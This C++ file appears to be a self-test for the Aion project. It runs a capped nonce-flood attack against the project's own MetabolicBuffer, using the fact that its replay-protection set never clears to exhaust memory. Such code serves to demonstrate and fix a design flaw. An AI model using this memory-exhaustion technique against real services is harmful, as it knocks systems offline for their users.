#include <iostream>
#include <thread>
#include <vector>
#include <atomic>
#include <chrono>
#include <set>

// UNITY BUILD
#include "../../core/src/MetabolicBuffer.cpp"

namespace Aion {
namespace Attack {

class EntropyExhaustion {
public:
    static void Run() {
        std::cout << "\n[HACKER] Initiating 'Entropy Exhaustion' (Nonce Flood)..." << std::endl;

        Core::MetabolicBuffer target;

        // ATTACK VECTOR:
        // The MetabolicBuffer uses `std::set<uint64_t> seen_nonces` to prevent replay attacks.
        // This set NEVER clears.
        // If we send 10 Million unique nonces, we consume RAM linearly.
        // 10M * 8 bytes (node overhead ~32 bytes) = ~320MB.
        // In a constrained container, this will trigger OOM or massive GC pauses (if managed, but this is C++ so swap thrashing).

        uint64_t nonce = 0;
        int packets = 0;

        auto start = std::chrono::high_resolution_clock::now();

        try {
            while(true) {
                // We don't even need valid data, just unique nonces
                target.ingest("trash", "attack", nonce++);
                packets++;

                if (packets % 100000 == 0) {
                    auto now = std::chrono::high_resolution_clock::now();
                    long ms = std::chrono::duration_cast<std::chrono::milliseconds>(now - start).count();
                    std::cout << "[HACKER] Flooded " << packets << " nonces. RAM usage rising... (" << ms << "ms)" << std::endl;

                    if (packets >= 5000000) { // Cap for test safety, but proves the point
                        std::cout << "[HACKER] 5 Million Nonces injected. System should be sluggish." << std::endl;
                        break;
                    }
                }
            }
        } catch (std::bad_alloc& e) {
            std::cout << "[HACKER] SUCCESS: System Crashed (Out of Memory)!" << std::endl;
        }

        std::cout << "[HACKER] Attack Complete. The Fortress is clogged." << std::endl;
    }
};

}
}

int main() {
    Aion::Attack::EntropyExhaustion::Run();
    return 0;
}
